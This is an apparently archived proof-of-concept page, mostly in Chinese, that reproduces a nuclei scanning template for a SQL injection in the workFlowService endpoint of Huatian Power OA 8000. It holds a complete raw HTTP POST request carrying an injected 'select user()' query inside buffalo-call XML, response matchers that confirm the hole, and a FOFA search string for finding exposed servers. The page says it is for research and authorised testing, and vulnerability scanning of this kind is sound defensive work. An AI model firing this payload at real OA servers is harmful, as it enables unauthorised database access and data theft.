---
title: 'huatian-oa8000-sqli: Huatian Power OA 8000 workFlowService - SQL injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: HuatianOA8000
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huatian-oa8000-sqli.yaml
biupoc_url: https://poc.biu.life/ti/QUNhV2KyCG-dQE7V95tEZwpFz_nKZlymkEjjUw5l9wgL2lp_az0QZatXYboeJs8ayRCn8jeHtRdCHK6u_U8qTvQEY82tRgsv8YU_FKRipwNSkQt-p_2aEjNM7w
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huatian-oa8000-sqli.yaml
- https://s4e.io/tools/huatian-power-oa-8000-workflowservice-sql-injection
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huatian/huatian-oa-sqli.yaml
- https://vulners.com/cnvd/CNVD-2022-85618
- https://stack.chaitin.com/poc/detail/357
- https://s4e.io/tools/huatian-power-oa-8000-sql-injection
---

# huatian-oa8000-sqli: Huatian Power OA 8000 workFlowService - SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QUNhV2KyCG-dQE7V95tEZwpFz_nKZlymkEjjUw5l9wgL2lp_az0QZatXYboeJs8ayRCn8jeHtRdCHK6u_U8qTvQEY82tRgsv8YU_FKRipwNSkQt-p_2aEjNM7w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HuatianOA8000
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the workFlowService interface of Huatian Power OA 8000 version, through which an attacker can obtain sensitive database information

## PoC

```yaml
id: huatian-oa8000-sqli

info:
  name: Huatian Power OA 8000 workFlowService - SQL injection
  author: SleepingBag945
  severity: critical
  description: |
    There is a SQL injection vulnerability in the workFlowService interface of Huatian Power OA 8000 version, through which an attacker can obtain sensitive database information
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E5%8D%8E%E5%A4%A9OA/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%208000%E7%89%88%20workFlowService%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="华天动力-OA8000"
  tags: huatian,oa,sqli,vuln

http:
  - raw:
      - |
        POST /OAapp/bfapp/buffalo/workFlowService HTTP/1.1
        Host: {{Hostname}}

        <buffalo-call>
        <method>getDataListForTree</method>
        <string>select user()</string>
        </buffalo-call>

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/xml")'
          - 'contains_all(body,"<buffalo-reply>" ,"<string>user()")'
        condition: and
# digest: 4a0a0047304502210097e06939a78a8fbe67eaf53d10dd193791d9d05c05dcf18475d34edf84db1c53022029da31705736648c9c3ef64b6e97f8198808a87b449c9d070d44acdd042d1dbe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_huatian-oa8000-sqli-huatian-power-oa-8000-workflowservice-sql-injection.yaml`](../../pocs/2025/2025_huatian-oa8000-sqli-huatian-power-oa-8000-workflowservice-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/huatian-oa8000-sqli.yaml
- https://s4e.io/tools/huatian-power-oa-8000-workflowservice-sql-injection
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huatian/huatian-oa-sqli.yaml
- https://vulners.com/cnvd/CNVD-2022-85618
- https://stack.chaitin.com/poc/detail/357
- https://s4e.io/tools/huatian-power-oa-8000-sql-injection
